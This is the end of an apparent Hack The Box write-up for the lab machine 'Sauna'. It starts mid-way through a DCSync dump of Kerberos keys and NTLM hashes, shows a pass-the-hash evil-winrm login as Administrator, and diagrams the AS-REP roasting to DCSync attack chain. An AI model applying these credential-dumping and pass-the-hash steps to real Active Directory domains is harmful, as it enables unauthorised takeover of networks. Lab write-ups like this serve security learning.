Administrator:aes256-cts-hmac-sha1-96:42ee4a7abee32410f470fed37ae9660535ac56eeb73928ec783b015d623fc657
Administrator:aes128-cts-hmac-sha1-96:a9f3769c592a8a231c3c972c4050be4e
Administrator:des-cbc-md5:fb8f321c64cea87f

krbtgt:aes256-cts-hmac-sha1-96:83c18194bf8bd3949d4d0d94584b868b9d5f2a54d3d6f3012fe0921585519f24
krbtgt:aes128-cts-hmac-sha1-96:c824894df4c4c621394c079b42032fa9
krbtgt:des-cbc-md5:c170d5dc3edfc1d9

EGOTISTICAL-BANK.LOCAL\HSmith:aes256-cts-hmac-sha1-96:5875ff00ac5e82869de5143417dc51e2a7acefae665f50ed840a112f15963324
EGOTISTICAL-BANK.LOCAL\HSmith:aes128-cts-hmac-sha1-96:909929b037d273e6a8828c362faa59e9
EGOTISTICAL-BANK.LOCAL\HSmith:des-cbc-md5:1c73b99168d3f8c7

EGOTISTICAL-BANK.LOCAL\FSmith:aes256-cts-hmac-sha1-96:8bb69cf20ac8e4dddb4b8065d6d622ec805848922026586878422af67ebd61e2
EGOTISTICAL-BANK.LOCAL\FSmith:aes128-cts-hmac-sha1-96:6c6b07440ed43f8d15e671846d5b843b
EGOTISTICAL-BANK.LOCAL\FSmith:des-cbc-md5:b50e02ab0d85f76b

EGOTISTICAL-BANK.LOCAL\svc_loanmgr:aes256-cts-hmac-sha1-96:6f7fd4e71acd990a534bf98df1cb8be43cb476b00a8b4495e2538cff2efaacba
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:aes128-cts-hmac-sha1-96:8ea32a31a1e22cb272870d79ca6d972c
EGOTISTICAL-BANK.LOCAL\svc_loanmgr:des-cbc-md5:2a896d16c28cf4a2

SAUNA$:aes256-cts-hmac-sha1-96:54d1cec3fa2ee61d175c2ea86265b04ca68c20987a7a86b3f5244c49a15f7cc8
SAUNA$:aes128-cts-hmac-sha1-96:d0d6cc92fac312e6214a52fe7f4c0af6
SAUNA$:des-cbc-md5:0d23eff4e57aab86

[*] Cleaning up...
```

We got the NTLM hash for all the users.

The important ones are:

```text
Administrator ... :823452073d75b9d1cf70ebdf86c7f98e

HSmith        ... :58a52d36c84fb7f5f1beab9a201db1dd

FSmith        ... :58a52d36c84fb7f5f1beab9a201db1dd

svc_loanmgr   ... :9cb31797c39a9b170b04058ba2bba48c
```

Most importantly, we now have the Administrator NTLM hash:

```text
823452073d75b9d1cf70ebdf86c7f98e
```

---

# Root Flag

Since we have the Administrator NTLM hash, we can authenticate to WinRM using pass-the-hash.

```text
┌──(frey㉿freyxor)-[~/hackthebox/machine/sauna]

└─$ evil-winrm -u "Administrator" -H 823452073d75b9d1cf70ebdf86c7f98e -i 10.129.32.91

Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\Administrator\Documents> type ..\Desktop\root.txt

539d43734a2015ca4cd1260ab6bf180d

*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami

egotisticalbank\administrator

*Evil-WinRM* PS C:\Users\Administrator\Documents>
```

And that's root.

### Root Flag

```text
539d43734a2015ca4cd1260ab6bf180d
```

---

# Summary

The complete attack chain:

```text
                    AD
                    │
          ┌─────────┴─────────┐
          ↓                   ↓
       fsmith            svc_loanmgr
          │                   │
  Pre-auth disabled      GetChangesAll
          │                   │
          ↓                   ↓
    AS-REP Roast            DCSync
          │                   │
          ↓                   ↓
    Crack password       NTLM hashes
          │                   │
          ↓                   ↓
       fsmith          Administrator hash
          │                   │
          └─────────┬─────────┘
                    ↓
              Administrator
                    │
                    ↓
                  Root
```

The full attack path was:

```text
Website
   ↓
User enumeration
   ↓
AS-REP Roasting
   ↓
fsmith credentials
   ↓
WinRM
   ↓
Winlogon registry
   ↓
svc_loanmgr credentials
   ↓
BloodHound
   ↓
GetChanges + GetChangesAll
   ↓
DCSync
   ↓
Administrator NTLM hash
   ↓
Pass-the-Hash
   ↓
Administrator
   ↓
Root flag
```

## Final Takeaways

The biggest things I learned from this machine were:

* Always enumerate users when a website exposes employee information.
* In an AD environment, always check for **AS-REP Roasting**.
* Don't stop after getting a low-privileged shell.
* `whoami /all` is always a good first privilege-enumeration command.
* BloodHound is extremely useful for finding AD relationships and permissions.
* During Windows privilege escalation, remember to check the **Winlogon registry**.
* `GetChanges + GetChangesAll` should immediately make you think about **DCSync**.
* DCSync can retrieve credential material through AD replication.
* Once you have an Administrator NTLM hash, WinRM can be used for pass-the-hash authentication.

Well I guess I should be doing more write-ups and again if you have any questions or just want to say hi you can connect with me through discord at `fr6ey`.
